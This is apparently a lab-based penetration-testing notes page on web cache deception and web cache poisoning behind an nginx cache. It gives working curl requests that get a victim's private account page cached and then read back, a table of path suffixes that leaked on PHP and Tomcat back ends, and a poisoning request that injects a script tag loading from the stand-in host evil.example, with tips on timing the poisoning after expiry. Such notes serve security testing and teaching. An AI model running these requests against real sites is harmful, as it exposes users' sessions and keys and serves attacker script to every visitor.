# Web Cache Poisoning and Deception

{% hint style="info" %}
Reproduced in a lab with nginx 1.27.5 as caching proxy in front of four back ends: Express 4 (Node 20), Flask on gunicorn, PHP 8.3.37 on Apache 2.4.71 and Tomcat 9.0.124. Other caches and CDNs build their keys and rules differently and were not tested.
{% endhint %}

## Web cache deception

The cache stores responses by file extension (`\.(css|js|ico|png)$`) and the back end still serves a private page for a URL that ends with that extension. The victim opens the link while logged in, the private response is stored, and the attacker requests the same URL.

```bash
#1. Victim (authenticated) visits the crafted URL
curl -s -H 'Cookie: session=VICTIM' 'https://target/account.php/x.css'

#2. Attacker requests the same URL without cookies and gets the stored response
curl -s -D- 'https://target/account.php/x.css'
#X-Cache: HIT
#ACCOUNT of session=VICTIM apikey=...
```

### Which suffix works on each back end

22 suffixes were tested on each back end. These are the ones that returned the private page and were cached:

| Back end | Private endpoint | Suffixes that leaked |
| --- | --- | --- |
| PHP on Apache | `/account.php` | `/x.css`  `/.css`  `//x.css` |
| Tomcat | `/account.jsp` | `;x.css` |
| Express (exact route) | `/account` | None |
| Flask (exact route) | `/account` | None |

Suffixes that never worked in the lab: `.css`, `%3bx.css`, `%2fx.css`, `%0ax.css`, `%23x.css`, `%3fx.css`, `$x.css`, `!x.css`, `~x.css`, `,x.css`, `:x.css`, `%09x.css`, `%20x.css`, `%5cx.css`, `/..%2fx.css`, `%2f..%2fx.css`.

* `%00x.css` is rejected by nginx itself (400).
* `?x.css` reaches the private page on every back end but is not cached: the extension rule is matched against the path, not the query string.
* Express and Flask answer 404 to every variant when the route is an exact path. They become vulnerable only if the application defines a wildcard route.
* The lab cache ignores the `Cache-Control` and `Set-Cookie` headers of the back end (`proxy_ignore_headers`). Without that setting nginx does not store responses that set cookies or forbid caching.

### Testing safely

Use a unique file name on every attempt (`x1.css`, `x2.css`) so that you never read or overwrite an entry created by a real user, and test with two of your own accounts.

## Web cache poisoning

An input that is **not** part of the cache key changes the response. The poisoned response is stored and served to everyone who requests the same key.

```bash
#The back end builds a script URL from X-Forwarded-Host
#1. Poison a key that only you use (cache buster in the query string)
curl -s -H 'X-Forwarded-Host: evil.example' 'https://target/?cb=2'
#<script src="//evil.example/app.js"></script>      X-Cache: MISS

#2. Same URL without the header: served from the cache
curl -s 'https://target/?cb=2'
#<script src="//evil.example/app.js"></script>      X-Cache: HIT
```

Observed with the default nginx cache key (`$scheme$proxy_host$request_uri`):

* The query string is part of the key and is compared as raw text: `/?cb=2` and `/?cb=2&` are different entries. A cache buster parameter isolates your tests.
* An entry that is already cached cannot be poisoned until it expires: the request with the header returned the clean stored copy (`X-Cache: HIT`). Send the poisoning request right after expiry.
* The `Host` header sent by the client is not part of the default key: a request with `Host: other.example` received the entry poisoned through another host name of the same server block.
